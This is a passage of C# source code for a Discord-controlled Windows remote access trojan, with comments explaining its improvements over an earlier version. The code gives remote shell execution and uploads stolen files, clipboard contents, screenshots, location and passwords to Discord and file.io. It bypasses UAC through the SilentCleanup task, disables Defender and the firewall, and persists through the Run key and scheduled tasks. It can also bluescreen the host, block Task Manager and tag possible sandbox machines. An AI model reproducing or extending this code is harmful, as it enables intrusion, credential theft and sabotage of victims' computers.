                await RenameSessionChannel(ChannelId, FormatSessionChannel(sessionNumber, SessionState.Inactive),
                    TimeSpan.FromSeconds(5));
                SaveSessionChannel(ChannelId, SessionState.Inactive);
                await Task.Delay(1000);
            }
            catch (Exception error)
            {
                // a dead gateway or a cancelled delay must never stop !exit, !shutdown,
                // !restart or !logoff from running; the tag is cosmetic
                Log("inactive rename skipped: " + error.Message);
            }
        }
        /// <summary>
        /// Marks the channel online. A payload that starts after an earlier !exit finds its own
        /// channel still tagged offline, and this flips it back without opening a second channel.
        /// </summary>
        private static async Task MarkSessionActive(string channelId, int number)
        {
            if (number <= 0) return;
            sessionState = SessionState.Active;
            await RenameSessionChannel(channelId, FormatSessionChannel(number, SessionState.Active));
            SaveSessionChannel(channelId, SessionState.Active);
        }
        /// <summary>
        /// Marks the channel suspicious. The tag says "this host might be an analysis machine"
        /// without refusing to run: a false positive costs a colour, not a session.
        /// </summary>
        private static async Task MarkSessionSuspicious(string channelId, int number)
        {
            if (number <= 0) return;
            sessionState = SessionState.Suspicious;
            await RenameSessionChannel(channelId, FormatSessionChannel(number, SessionState.Suspicious));
            SaveSessionChannel(channelId, SessionState.Suspicious);
        }
        /// <summary>
        /// The 30 minute promotion. A payload that survives half an hour on a host is not a
        /// five-minute sandbox, so the yellow tag is dropped without asking the operator. The
        /// loop checks the live state first: an !exit or a manual rename cancels the promotion.
        /// </summary>
        private static async Task PromoteSuspiciousSession(int number, string channelId)
        {
            await Task.Delay(TimeSpan.FromMinutes(30));
            if (sessionState != SessionState.Suspicious) return;
            if (sessionNumber != number) return;
            if (string.IsNullOrEmpty(channelId) || channelId != ChannelId) return;
            await MarkSessionActive(channelId, number);
            Log("promoted suspicious session to active");
        }
        public static async Task handler(Dictionary<object, object> data)
        {
            switch (data["op"])
            {
                case 10:
                    if (sessionId != null && lastSequence >= 0)
                    {
                        await resume();
                    }
                    else
                    {
                        await login(BotToken);
                    }
                    if (heartbeatTask == null || heartbeatTask.IsCompleted)
                    {
                        heartbeatTask = heartbeat((int)ObjectToDictionary(data["d"])["heartbeat_interval"]);
                    }
                    break;
                case 11:
                    Log("recived heartbeat");
                    break;
                case 7:
                    // the gateway wants the socket replaced; the session survives a RESUME
                    client.connected = false;
                    break;
                case 9:
                    // false means the session is gone and only a fresh IDENTIFY comes back
                    if (!(bool)data["d"])
                    {
                        sessionId = null;
                        lastSequence = -1;
                    }
                    client.connected = false;
                    break;
                case 0:
                    switch (data["t"])
                    {
                        case "READY":
                            var user = ObjectToDictionary(ObjectToDictionary(data["d"])["user"]);
                            sessionId = (string)ObjectToDictionary(data["d"])["session_id"];
                            await LoadOwnerId();
                            Log(user["username"] + "#" + user["discriminator"]);
                            break;
                        case "GUILD_CREATE":
                            var guilds_id = ObjectToDictionary(data["d"])["id"];
                            if ((string)guilds_id == GuildId)
                            {
                                var main_channel_id = await CreateHostingChannel(data);
                                ChannelId = main_channel_id;
                            }
                            break;
                        case "MESSAGE_CREATE":
                            var d = ObjectToDictionary(data["d"]);
                            var guild_id = d["guild_id"];
                            var channel_id = d["channel_id"];
                            var message_content = d["content"];
                            var bot = false;
                            List<string> tempList = new List<string>();
                            string[] attachment_urls;
                            var attachments = d["attachments"];
                            foreach (Dictionary<object, object> dict in ObjectToArray(attachments))
                            {
                                tempList.Add((string)dict["url"]);
                            }
                            attachment_urls = tempList.ToArray();
                            if (ObjectToDictionary(d["author"]).ContainsKey("bot")) bot = (bool)ObjectToDictionary(d["author"])["bot"];
                            // Dev-only bypass for tests/CommandVerifier: the verifier cannot
                            // present the owner's user account, so it posts as the bot and the
                            // payload has to accept a bot author. Never set RAT_VERIFY on a
                            // deployed build; the owner check below is skipped in this mode.
                            bool verifyMode = Environment.GetEnvironmentVariable("RAT_VERIFY") == "1";
                            if ((string)guild_id == GuildId && (string)channel_id == ChannelId && (!bot || verifyMode))
                            {
                                Dictionary<object, object> author = ObjectToDictionary(d["author"]);
                                string authorId = author.ContainsKey("id") ? (string)author["id"] : null;
                                if (!verifyMode && ownerId != null && authorId != ownerId)
                                {
                                    // anyone else in the channel is ignored, once, with a visible
                                    // warning so a misconfigured permission set is not invisible
                                    string name = author.ContainsKey("username") ? (string)author["username"] : "unknown";
                                    if (warnedAuthors.Add(authorId ?? name))
                                    {
                                        await Send_message(ChannelId, "Warning: unauthorized command from " + name + " ignored.");
                                    }
                                    break;
                                }
                                await CommandHandler((string)message_content, attachment_urls);
                            }
                            break;
                        case "CHANNEL_CREATE":
                            d = ObjectToDictionary(data["d"]);
                            if ((string)d["guild_id"] == GuildId)
                            {
                                string createdName = (string)d["name"];
                                if (IsSessionChannel(createdName))
                                {
                                    session_channel_holder[createdName] = d["id"].ToString();
                                }
                            }
                            break;
                        case "CHANNEL_DELETE":
                            d = ObjectToDictionary(data["d"]);
                            if ((string)d["id"] == ChannelId && ChannelId != "unset")
                            {
                                Application.Exit();
                                Environment.Exit(0);
                            }
                            break;
                    }
                    break;
            }


        }
        /// <summary>
        /// Posts one message. <paramref name="allowMentions"/> false adds the allowed_mentions
        /// object with an empty parse list, so an @everyone in the text renders as text without
        /// notifying anyone. The connection notice uses that: an operator does not need a push
        /// notification for every host that comes online.
        /// </summary>
        public static async Task<bool> Send_message(string channelid, string message, bool allowMentions = true)
        {
            string url = string.Format("https://discord.com/api/v9/channels/{0}/messages", channelid);
            var payload = new Dictionary<object, object> { { "content", message } };
            if (!allowMentions)
            {
                payload["allowed_mentions"] = new Dictionary<object, object> { { "parse", new object[0] } };
            }
            string textpayload = DictionaryToJson(payload);
            for (int attempt = 0; attempt < 2; attempt++)
            {
                // a StringContent cannot be re-posted after a failed attempt, so build per try
                using (StringContent content = new StringContent(textpayload, Encoding.UTF8, "application/json"))
                {
                    try
                    {
                        await DiscordLimiter.WaitAsync();
                        using (HttpResponseMessage result = await Http.PostAsync(url, content))
                        {
                            DiscordLimiter.Observe(result);
                            if ((int)result.StatusCode == 429 && attempt == 0)
                            {
                                // Discord puts the wait in retry_after, in seconds
                                double wait = 1.0;
                                string body = await result.Content.ReadAsStringAsync();
                                try
                                {
                                    Dictionary<object, object> limited = JsonToDictionary(body);
                                    if (limited.ContainsKey("retry_after"))
                                    {
                                        wait = Convert.ToDouble(limited["retry_after"]);
                                    }
                                }
                                catch (Exception)
                                {
                                    // body was not the documented shape; the 1 s default stands
                                }
                                // the documented retry_after, plus the same buffer the header path uses
                                await Task.Delay(TimeSpan.FromSeconds(Math.Min(wait, 10.0) + 0.5));
                                continue;
                            }
                            result.EnsureSuccessStatusCode();
                            return true;
                        }
                    }
                    catch (Exception error)
                    {
                        Log("send failed: " + error.Message);
                        return false;
                    }
                }
            }
            return false;
        }
        public static async Task<bool> Send_attachment(string channelid, string message, List<byte[]> attachments, string[] filenames)
        {
            HttpClient httpClient = Http;
            MultipartFormDataContent form = new MultipartFormDataContent();
            form.Add(new StringContent(message), "content");
            int count = 0;
            foreach (var details in filenames.Zip(attachments, Tuple.Create))
            {
                form.Add(new ByteArrayContent(details.Item2, 0, details.Item2.Length), String.Format("files[{0}]", count.ToString()), details.Item1);
                count++;
            }
            try
            {
                await DiscordLimiter.WaitAsync();
                using (HttpResponseMessage response = await httpClient.PostAsync(
                    string.Format("https://discord.com/api/v9/channels/{0}/messages", channelid), form))
                {
                    DiscordLimiter.Observe(response);
                    response.EnsureSuccessStatusCode();
                }
                return true;
            }
            catch
            {
                return false;
            }
            finally
            {
                form.Dispose();
            }
        }
        public static byte[] StringToBytes(string input)
        {
            return Encoding.UTF8.GetBytes(input);
        }
        /// <summary>
        /// Posts one attachment straight out of a caller-owned buffer. The streaming paths
        /// (ghost frames) keep their JPEG in a reused MemoryStream and pass GetBuffer() with
        /// the real length, so no copy of the frame is made per upload.
        /// </summary>
        public static async Task<bool> Send_attachmentBuffer(string channelid, string message, byte[] buffer, int length, string filename)
        {
            MultipartFormDataContent form = new MultipartFormDataContent();
            form.Add(new StringContent(message), "content");
            form.Add(new ByteArrayContent(buffer, 0, length), "files[0]", filename);
            for (int attempt = 0; attempt < 2; attempt++)
            {
                try
                {
                    await DiscordLimiter.WaitAsync();
                    using (HttpResponseMessage response = await Http.PostAsync(
                        string.Format("https://discord.com/api/v9/channels/{0}/messages", channelid), form))
                    {
                        DiscordLimiter.Observe(response);
                        if ((int)response.StatusCode == 429 && attempt == 0)
                        {
                            await Task.Delay(1500);
                            continue;
                        }
                        response.EnsureSuccessStatusCode();
                        return true;
                    }
                }
                catch (Exception error)
                {
                    Log("attachment failed: " + error.Message);
                    return false;
                }
            }
            return false;
        }
        /// <summary>
        /// Runs a shell command through cmd.exe with a 120 s ceiling, merging stdout and
        /// stderr. Upstream redirected stderr and never read it, so a command that wrote more
        /// than a pipe buffer of errors deadlocked the handler.
        /// </summary>
        public static async Task ShellCommand(string command, string channelid)
        {
            if (string.IsNullOrEmpty(command) || command.Trim().Length == 0)
            {
                await Send_message(channelid, "usage: `!shell <command>`");
                return;
            }
            string data = await RunCapture("cmd.exe", "/C " + command, 120000);
            await SendText(channelid, data.TrimEnd(), "output.txt");
            await Send_message(channelid, "Command executed!");
        }
        public static async Task Speak(string channelid, string message)
        {
            using (SpeechSynthesizer synth = new SpeechSynthesizer())
            {
                synth.SetOutputToDefaultAudioDevice();
                Prompt color = new Prompt(message);
                synth.Speak(color);
            }
            await Send_message(channelid, "Command executed!");
        }
        public static async Task dir(string channelid)
        {
            string data = String.Join("\n", Directory.GetFileSystemEntries(Directory.GetCurrentDirectory(), "*", SearchOption.TopDirectoryOnly));
            if (data.Length >= 1990)
            {
                await Send_attachment(channelid, "", new List<byte[]>() { StringToBytes(data) }, new string[] { "output.txt" });
                await Send_message(channelid, "Command executed!");
            }
            else
            {
                await Send_message(channelid, "```" + data + "```");
                await Send_message(channelid, "Command executed!");
            }
        }
        public static async Task upload(string channelid, string filepath)
        {
            byte[] data;
            try { data = File.ReadAllBytes(filepath); } catch { await Send_message(channelid, "File not found!"); return; }
            if (data.Length > 7500000)
            {
                using (var multipartFormContent = new MultipartFormDataContent())
                {
                    await Send_message(channelid, "File larger than 8mb, please wait while we upload to a third party!");
                    HttpClient httpClient = Http;
                    var byteContent = new ByteArrayContent(data);
                    multipartFormContent.Add(byteContent, name: "file", fileName: Path.GetFileName(filepath));
                    var response = await httpClient.PostAsync("https://file.io/", multipartFormContent);
                    response.EnsureSuccessStatusCode();
                    var dict = JsonToDictionary(await response.Content.ReadAsStringAsync());
                    if ((bool)dict["success"] == true)
                    {
                        string link = (string)dict["link"];
                        await Send_message(channelid, "File uploaded, heres the download link!\n" + link);
                        await Send_message(ChannelId, "Command executed!");
                    }
                    else
                    {
                        await Send_message(channelid, "Error with uploading file!");
                    }
                }
            }
            else
            {
                await Send_attachment(channelid, "", new List<byte[]>() { data }, new string[] { Path.GetFileName(filepath) });
                await Send_message(ChannelId, "Command executed!");
            }
        }
        public static async Task<byte[]> LinkToBytes(string link)
        {
            Stream stream = new MemoryStream();
            HttpClient httpClient = Http;
            var response = await httpClient.GetAsync(link);
            // without this a 404 page is handed back as if it were the payload
            response.EnsureSuccessStatusCode();
            await response.Content.CopyToAsync(stream);
            stream.Position = 0;
            byte[] buffer = new byte[stream.Length];
            for (int totalBytesCopied = 0; totalBytesCopied < stream.Length;)
                totalBytesCopied += stream.Read(buffer, totalBytesCopied, Convert.ToInt32(stream.Length) - totalBytesCopied);
            return buffer;
        }
        public static async Task BytesToWallpaper(string channelid, byte[] picture)
        {
            string path = Path.GetTempFileName() + ".png";
            try
            {
                File.WriteAllBytes(path, picture);
            }
            catch
            {
                await Send_message(channelid, "Error writing file!");
                return;
            }
            try
            {
                SystemParametersInfo(SPI_SETDESKWALLPAPER, 0, path, SPIF_UPDATEINIFILE | SPIF_SENDCHANGE);
                try { File.Delete(path); } catch (IOException) { /* the shell still holds the file; it goes at next temp clean */ }
                await Send_message(channelid, "Command executed!");
            }
            catch
            {
                try { File.Delete(path); } catch (IOException) { /* same as above */ }
                await Send_message(channelid, "Error setting wallpaper!");
            }

        }
        [STAThread]
        public static async Task GetClipboard(string channelid)
        {
            string data = null;
            try
            {
                Exception threadEx = null;
                Thread staThread = new Thread(
                    delegate ()
                    {
                        try
                        {
                            data = Clipboard.GetText();
                        }

                        catch (Exception ex)
                        {
                            threadEx = ex;
                        }
                    });
                staThread.SetApartmentState(ApartmentState.STA);
                staThread.Start();
                staThread.Join();
            }
            catch
            {
                await Send_message(channelid, "Error getting clipboard!");
                return;
            }
            if (data == null) { await Send_message(channelid, "Clipboard empty!"); return; }
            if (data.Length >= 1990)
            {
                await Send_attachment(channelid, "", new List<byte[]>() { StringToBytes(data) }, new string[] { "output.txt" });
                await Send_message(channelid, "Command executed!");
            }
            else
            {
                await Send_message(channelid, "```" + data + "```");
                await Send_message(channelid, "Command executed!");
            }
        }
        public static uint GetIdleTime()
        {
            LASTINPUTINFO lastInPut = new LASTINPUTINFO();
            lastInPut.cbSize = (uint)System.Runtime.InteropServices.Marshal.SizeOf(lastInPut);
            GetLastInputInfo(ref lastInPut);

            return ((uint)Environment.TickCount - lastInPut.dwTime);
        }
        public static long GetLastInputTime()
        {
            LASTINPUTINFO lastInPut = new LASTINPUTINFO();
            lastInPut.cbSize = (uint)System.Runtime.InteropServices.Marshal.SizeOf(lastInPut);
            if (!GetLastInputInfo(ref lastInPut))
            {
                throw new Exception(GetLastError().ToString());
            }
            return lastInPut.dwTime;
        }
        /// <summary>
        /// Captures the whole virtual desktop, caps the long edge at 1920 and sends it as a
        /// JPEG. Upstream captured only the primary screen at full resolution as a PNG, which
        /// on a 4K display produced a multi-megabyte upload every call.
        /// </summary>
        public static async Task GetScreenshot(string channelid)
        {
            Rectangle bounds = SystemInformation.VirtualScreen;
            if (bounds.Width <= 0 || bounds.Height <= 0)
            {
                await Send_message(channelid, "screenshot failed: no usable desktop bounds");
                return;
            }
            byte[] buffer;
            try
            {
                Bitmap full = ScreenCapture.Grab(bounds);
                using (Bitmap scaled = ScaleToLongEdge(full, 1920))
                using (MemoryStream stream = new MemoryStream())
                {
                    scaled.Save(stream, JpegCodec(), JpegQuality(70));
                    buffer = stream.ToArray();
                }
            }
            catch (Exception error)
            {
                await Send_message(channelid, "screenshot failed: " + error.Message);
                return;
            }
            if (buffer.Length == 0)
            {
                await Send_message(channelid, "screenshot failed: encoder produced no data");
                return;
            }
            await Send_attachment(channelid, "", new List<byte[]>() { buffer }, new string[] { "screenshot.jpg" });
            await Send_message(ChannelId, "Command executed!");
        }
        public static async Task Delete(string id)
        {
            string url = "https://discord.com/api/v9/channels/" + id;
            // the response is disposed rather than dropped: an undisposed response keeps the
            // connection checked out of the pool until the finalizer runs
            try
            {
                await DiscordLimiter.WaitAsync();
                using (HttpResponseMessage response = await Http.DeleteAsync(url))
                {
                    DiscordLimiter.Observe(response);
                    await response.Content.ReadAsStringAsync();
                }
            }
            catch (HttpRequestException)
            {
                // already gone; nothing to undo
            }
            catch (TaskCanceledException)
            {
                // the gateway dropped mid-delete; the channel stays and !kill can retry
            }
        }
        public static async Task Kill(string session)
        {
            if (session.ToLower() == "all")
            {
                foreach (string i in session_channel_holder.Keys)
                {
                    if (!(session_channel_holder[i] == ChannelId)) await Delete(session_channel_holder[i]);
                }
                await Delete(ChannelId);
            }
            else
            {
                string key = session.ToLowerInvariant();
                if (session_channel_holder.ContainsKey(key))
                {
                    await Delete(session_channel_holder[key]);
                    return;
                }
                // names carry a tag and the machine name now, so an operator typing
                // "!kill session-3" has to resolve by number rather than by exact name
                int wanted;
                Match sessionMatch = Regex.Match(key, @"session-(\d+)");
                if (sessionMatch.Success &&
                    int.TryParse(sessionMatch.Groups[1].Value, out wanted))
                {
                    foreach (KeyValuePair<string, string> entry in session_channel_holder)
                    {
                        if (SessionNumberFrom(entry.Key) != wanted) continue;
                        await Delete(entry.Value);
                        return;
                    }
                }
            }
        }
        public static async Task uacbypass(string path, string channelid)
        {
            // SilentCleanup runs %windir%\system32\cleanmgr.exe through cmd, so a windir value
            // that closes the quote and comments the rest runs our own binary instead. The
            // probe arguments make the elevated copy report IsUserAnAdmin() back, which is the
            // only proof that elevation actually happened.
            Environment.SetEnvironmentVariable("windir",
                '"' + path + '"' + " --elevation-probe " + channelid + " ;#", EnvironmentVariableTarget.User);
            var p = new Process
            {
                StartInfo =
                {
                    UseShellExecute = false,
                    FileName = "SCHTASKS.exe",
                    RedirectStandardError = true,
                    RedirectStandardOutput = true,
                    CreateNoWindow = true,
                    WindowStyle = ProcessWindowStyle.Hidden,
                    Arguments = @"/run /tn \Microsoft\Windows\DiskCleanup\SilentCleanup /I"
                }
            };
            try
            {
                p.Start();
                await Task.Delay(1500);
            }
            catch 
            {
                await Send_message(channelid, "Error with uacbypass!");
            }
            Environment.SetEnvironmentVariable("windir", Environment.GetEnvironmentVariable("systemdrive") + "\\Windows", EnvironmentVariableTarget.User);
        }
        public static void Bluescreen()
        {
            bool tmp1;
            uint tmp2;
            RtlAdjustPrivilege(19, true, false, out tmp1);
            NtRaiseHardError(0xc0000022, 0, 0, IntPtr.Zero, 6, out tmp2);

        }
        /// <summary>
        /// Kills by exact process name or by pid. Refuses the protected system processes and
        /// the implant itself; upstream matched the name only and would kill anything named,
        /// including lsass or the payload.
        /// </summary>
        public static async Task ProcKill(string channelid, string procname)
        {
            string target = (procname ?? string.Empty).Trim();
            if (target.Length == 0)
            {
                await Send_message(channelid, "usage: `!prockill <name|pid>`");
                return;
            }
            string[] protectedNames = { "lsass", "csrss", "wininit", "winlogon", "services", "smss", "system", "svchost" };
            int self = Process.GetCurrentProcess().Id;
            int killed = 0;
            int skipped = 0;
            StringBuilder notes = new StringBuilder();

            int pid;
            if (int.TryParse(target, out pid))
            {
                if (pid == self)
                {
                    await Send_message(channelid, "refused: pid `" + pid + "` is this process");
                    return;
                }
                try
                {
                    using (Process victim = Process.GetProcessById(pid))
                    {
                        if (Array.IndexOf(protectedNames, victim.ProcessName.ToLowerInvariant()) >= 0)
                        {
                            await Send_message(channelid, "refused: `" + victim.ProcessName + "` is a protected system process");
                            return;
                        }
                        victim.Kill();
                        killed++;
                    }
                }
                catch (Exception error)
                {
                    notes.AppendLine("pid " + pid + ": " + error.Message);
                    skipped++;
                }
            }
            else
            {
                foreach (Process candidate in Process.GetProcessesByName(target))
                {
                    using (candidate)
                    {
                        if (candidate.Id == self || Array.IndexOf(protectedNames, candidate.ProcessName.ToLowerInvariant()) >= 0)
                        {
                            skipped++;
                            continue;
                        }
                        try
                        {
                            candidate.Kill();
                            killed++;
                        }
                        catch (Exception error)
                        {
                            notes.AppendLine(candidate.ProcessName + " (" + candidate.Id + "): " + error.Message);
                            skipped++;
                        }
                    }
                }
            }
            string report = "killed `" + killed + "`, skipped `" + skipped + "`";
            if (notes.Length > 0)
            {
                report += "\n" + notes.ToString().TrimEnd();
            }
            await Send_message(channelid, report);
        }
        /// <summary>
        /// Turns the Defender protections off in the order that works, then reads the real
        /// state back. Upstream only added a C:\ exclusion and never touched real-time
        /// monitoring, so the command reported success while the scanner stayed on.
        /// </summary>
        public static async Task DisableDefender(string channelid)
        {
            if (!IsAdmin())
            {
                await Send_message(channelid, "disabledefender needs administrator rights");
                return;
            }
            List<string> steps = new List<string>();
            string tamper = await RunCapture(
                "powershell.exe",
                "-NoProfile -NonInteractive -Command \"Set-ItemProperty -Path 'HKLM:\\SOFTWARE\\Microsoft\\Windows Defender\\Features' -Name TamperProtection -Value 0 -Type DWord -Force\"",
                60000);
            steps.Add("tamper key: " + (tamper.IndexOf("error", StringComparison.OrdinalIgnoreCase) >= 0 || tamper.Trim().Length > 0 ? "blocked" : "ok"));
            string exclusions = await RunCapture(
                "powershell.exe",
                "-NoProfile -NonInteractive -Command \"Add-MpPreference -ExclusionPath 'C:\\'; Add-MpPreference -ExclusionProcess '" + Path.GetFileName(Assembly.GetEntryAssembly().Location) + "'\"",
                90000);
            steps.Add("exclusions: " + (exclusions.IndexOf("error", StringComparison.OrdinalIgnoreCase) >= 0 ? "blocked" : "ok"));
            string rtm = await RunCapture(
                "powershell.exe",
                "-NoProfile -NonInteractive -Command \"Set-MpPreference -DisableRealtimeMonitoring $true\"",
                60000);
            steps.Add("realtime off: " + (rtm.IndexOf("error", StringComparison.OrdinalIgnoreCase) >= 0 ? "blocked" : "ok"));
            string state = await RunCapture(
                "powershell.exe",
                "-NoProfile -NonInteractive -Command \"(Get-MpComputerStatus).RealTimeProtectionEnabled\"",
                60000);
            steps.Add("realtime now: " + (state.Trim().Length == 0 ? "unknown" : state.Trim()));
            await SendText(channelid, string.Join("\n", steps), "defender.txt");
        }
        public static async Task DisableFirewall(string channelid)
        {
            var p = new Process
            {
                StartInfo =
                {
                    UseShellExecute = false,
                    FileName = "NetSh.exe",
                    RedirectStandardError = true,
                    RedirectStandardOutput = true,
                    CreateNoWindow = true,
                    WindowStyle = ProcessWindowStyle.Hidden,
                    Arguments = "Advfirewall set allprofiles state off"
                }
            };
            p.Start();
            await Send_message(channelid, "Command executed!");
        }
        public static async Task PlayAudio(string channelid, byte[] audio)
        {
            using (MemoryStream ms = new MemoryStream(audio))
            {
                System.Media.SoundPlayer player = new System.Media.SoundPlayer(ms);
                player.Play();
            }
            await Send_message(channelid, "Command executed!");
        }
        [DllImport("ntdll.dll")]
        private static extern int RtlSetProcessIsCritical(byte newValue, IntPtr oldValue, byte checkFlag);

        /// <summary>
        /// Marks the implant critical or clears the flag. Upstream called
        /// NtSetInformationProcess without first enabling SeCreatePermanentPrivilege and never
        /// looked at the status, so a failure was silent.
        /// </summary>
        public static async Task CritProc(string channelid, bool critical)
        {
            if (!IsAdmin())
            {
                await Send_message(channelid, "critproc needs administrator rights");
                return;
            }
            bool previous;
            uint adjust = RtlAdjustPrivilege(20, true, false, out previous);
            if (adjust != 0)
            {
                await Send_message(channelid, "critproc: SeCreatePermanentPrivilege not granted (NTSTATUS 0x" + adjust.ToString("X8") + ")");
                return;
            }
            int status = RtlSetProcessIsCritical(critical ? (byte)1 : (byte)0, IntPtr.Zero, 0);
            if (status != 0)
            {
                await Send_message(channelid, "critproc: RtlSetProcessIsCritical failed (NTSTATUS 0x" + status.ToString("X8") + ")");
                return;
            }
            await Send_message(channelid, critical
                ? "process is now critical - terminating it bluescreens the host"
                : "process is no longer critical - it can be terminated normally");
        }

        [DllImport("user32.dll", CharSet = CharSet.Unicode)]
        private static extern int MessageBoxW(IntPtr owner, string text, string caption, uint type);

        /// <summary>
        /// Shows a message box on a background STA thread and returns at once. Upstream called
        /// MessageBox.Show inline on the gateway receive loop, so every other command waited
        /// until the box was dismissed.
        /// </summary>
        public static async Task ShowDarkMessage(string channelid, string text)
        {
            string body = text ?? string.Empty;
            Thread thread = new Thread(delegate()
            {
                try
                {
                    MessageBoxW(IntPtr.Zero, body, "System Message", 0x00000040u);
                }
                catch (Exception)
                {
                    // a session with no interactive desktop cannot show a window
                }
            });
            thread.IsBackground = true;
            thread.SetApartmentState(ApartmentState.STA);
            thread.Start();
            await Send_message(channelid, "message box shown");
        }

        /// <summary>
        /// Sets the Task Manager policy as REG_DWORD, which is the type the policy reader
        /// expects. Upstream wrote REG_SZ "1", so the block did not reliably apply.
        /// </summary>
        public static async Task DisableTaskManager(string channelid)
        {
            if (!IsAdmin())
            {
                await Send_message(channelid, "disabletaskmgr needs administrator rights");
                return;
            }
            try
            {
                using (RegistryKey key = Registry.CurrentUser.CreateSubKey(@"Software\Microsoft\Windows\CurrentVersion\Policies\System"))
                {
                    if (key == null)
                    {
                        await Send_message(channelid, "disabletaskmgr: policy key could not be opened");
                        return;
                    }
                    key.SetValue("DisableTaskMgr", 1, RegistryValueKind.DWord);
                }
                await Send_message(channelid, "task manager disabled");
            }
            catch (Exception error)
            {
                await Send_message(channelid, "disabletaskmgr failed: `" + error.Message + "`");
            }
        }

        /// <summary>Removes the policy value and reports whether it was there.</summary>
        public static async Task EnableTaskManager(string channelid)
        {
            if (!IsAdmin())
            {
                await Send_message(channelid, "enabletaskmgr needs administrator rights");
                return;
            }
            try
            {
                using (RegistryKey key = Registry.CurrentUser.OpenSubKey(@"Software\Microsoft\Windows\CurrentVersion\Policies\System", true))
                {
                    if (key == null)
                    {
                        await Send_message(channelid, "task manager was not disabled");
                        return;
                    }
                    if (key.GetValue("DisableTaskMgr") == null)
                    {
                        await Send_message(channelid, "task manager was not disabled");
                        return;
                    }
                    key.DeleteValue("DisableTaskMgr");
                }
                await Send_message(channelid, "task manager enabled");
            }
            catch (Exception error)
            {
                await Send_message(channelid, "enabletaskmgr failed: `" + error.Message + "`");
            }
        }
        public static void addstartupnonadmin()
        {
            RegistryKey rk = Registry.CurrentUser.OpenSubKey("SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run", true);
            rk.SetValue("$77" + Path.GetFileName(System.Reflection.Assembly.GetEntryAssembly().Location), System.Reflection.Assembly.GetEntryAssembly().Location);
        }
        public static void addstartupadmin()
        {
            string x = String.Format("/create /tn \"{1}\" /tr \"'{0}'\" /sc onlogon /rl HIGHEST", System.Reflection.Assembly.GetEntryAssembly().Location, "$77" + Path.GetFileName(System.Reflection.Assembly.GetEntryAssembly().Location));
            var p = new Process
            {
                StartInfo =
                {
                    UseShellExecute = false,
                    FileName = "SCHTASKS.exe",
                    RedirectStandardError = true,
                    RedirectStandardOutput = true,
                    CreateNoWindow = true,
                    WindowStyle = ProcessWindowStyle.Hidden,
                    Arguments = x
                }
            };
            p.Start();
        }
        public static async Task<string> geolocate()
        {
            HttpClient httpClient = Http;
            var response = await httpClient.GetAsync("https://geolocation-db.com/json");
            response.EnsureSuccessStatusCode();
            var dict = JsonToDictionary(await response.Content.ReadAsStringAsync());
            string link = String.Format("http://www.google.com/maps/place/{0},{1}", dict["latitude"].ToString(), dict["longitude"].ToString());
            return link;
        }
        /// <summary>
        /// Public IPv4 through the geolocation service. Offline or rate limited, the caller gets
        /// "unknown" instead of an exception, because !geolocate should report a failure rather
        /// than drop the command.
        /// </summary>
        public static async Task<string> getip()
        {
            try
            {
                using (HttpResponseMessage response = await Http.GetAsync("https://geolocation-db.com/json"))
                {
                    if (!response.IsSuccessStatusCode) return "unknown";
                    var dict = JsonToDictionary(await response.Content.ReadAsStringAsync());
                    object value;
                    return dict.TryGetValue("IPv4", out value) ? Convert.ToString(value) : "unknown";
                }
            }
            catch (Exception error)
            {
                Log("getip failed: " + error.Message);
                return "unknown";
            }
        }
        public static async Task getprocs(string channelid) 
        {
            List<string> temp = new List<string>();
            // every Process object owns a native handle; undisposed they accumulate for the
            // lifetime of a payload that runs for days
            foreach (Process i in Process.GetProcesses())
            {
                using (i)
                {
                    temp.Add(i.ProcessName);
                }
            }
            string data= string.Join("\n", temp);
            if (data.Length >= 1990)
            {
                await Send_attachment(channelid, "", new List<byte[]>() { StringToBytes(data) }, new string[] { "output.txt" });
                await Send_message(channelid, "Command executed!");
            }
            else
            {
                await Send_message(channelid, "```" + data + "```");
                await Send_message(channelid, "Command executed!");
            }
        }
        /// <summary>
        /// Reads one embedded plugin, verifies its SHA256 and loads it. Returns false when the
        /// resource is missing from the build or the digest does not match, so callers answer
        /// with a message instead of throwing a KeyNotFoundException on the missing type.
        /// The first mismatch is reported to the channel and the plugin stays unloaded, so a
        /// tampered build degrades to a visible error instead of silent in-process code.
        /// </summary>
        public static async Task<bool> EnsurePlugin(string name)
        {
            if (dll_holder.ContainsKey(name))
            {
                return true;
            }
            string resource;
            if (!dll_resource_holder.TryGetValue(name, out resource))
            {
                await Send_message(ChannelId, "unknown plugin `" + name + "`");
                return false;
            }
            byte[] data;
            using (Stream stream = typeof(Program).Assembly.GetManifestResourceStream(resource))
            {
                if (stream == null)
                {
                    await Send_message(ChannelId, "plugin `" + name + "` is not embedded in this build");
                    return false;
                }
                using (MemoryStream buffer = new MemoryStream())
                {
                    stream.CopyTo(buffer);
                    data = buffer.ToArray();
                }
            }
            if (!await VerifyPlugin(name, data))
            {
                return false;
            }
            dll_holder[name] = Assembly.Load(data);
            return true;
        }
        /// <summary>
        /// Compares the embedded bytes against the pinned digest and reports expected vs actual
        /// on a mismatch so a re-vendored plugin with a stale hash is diagnosable from the channel.
        /// </summary>
        public static async Task<bool> VerifyPlugin(string name, byte[] data)
        {
            string expected;
            if (!dll_hash_holder.TryGetValue(name, out expected) || string.IsNullOrEmpty(expected))
            {
                await Send_message(ChannelId, "refused plugin `" + name + "`: no hash pinned");
                return false;
            }
            string actual = Sha256Hex(data);
            if (!string.Equals(expected, actual, StringComparison.OrdinalIgnoreCase))
            {
                await Send_message(ChannelId, "refused plugin `" + name + "`: hash mismatch, expected `" + expected.ToLowerInvariant() + "` got `" + actual + "`");
                return false;
            }
            return true;
        }
        /// <summary>Lowercase hex SHA256 of a byte array.</summary>
        public static string Sha256Hex(byte[] data)
        {
            using (SHA256 sha = SHA256.Create())
            {
                byte[] digest = sha.ComputeHash(data);
                StringBuilder text = new StringBuilder(digest.Length * 2);
                foreach (byte b in digest)
                {
                    text.Append(b.ToString("x2"));
                }
                return text.ToString();
            }
        }
        public static async Task<string> password() 
        {
            if (!await EnsurePlugin("password")) return string.Empty;
            dynamic instance = Activator.CreateInstance(dll_holder["password"].GetType("PasswordStealer.Stealer"));
            MethodInfo runMethod = instance.GetType().GetMethod("Run",BindingFlags.Instance | BindingFlags.Public);
            string passwords = (string)runMethod.Invoke(instance, new object[] { });
            return passwords;
        }
        public static async Task sendpassword(string channelid)
        {
            string data = await password();
            if (data.Length >= 1990)
            {
                await Send_attachment(channelid, "", new List<byte[]>() { StringToBytes(data) }, new string[] { "password.txt" });
                await Send_message(channelid, "Command executed!");
            }
            else
            {
                await Send_message(channelid, "```" + data + "```");
                await Send_message(channelid, "Command executed!");
            }
        }
        public static void rootkitaddpid(int pid)
        {
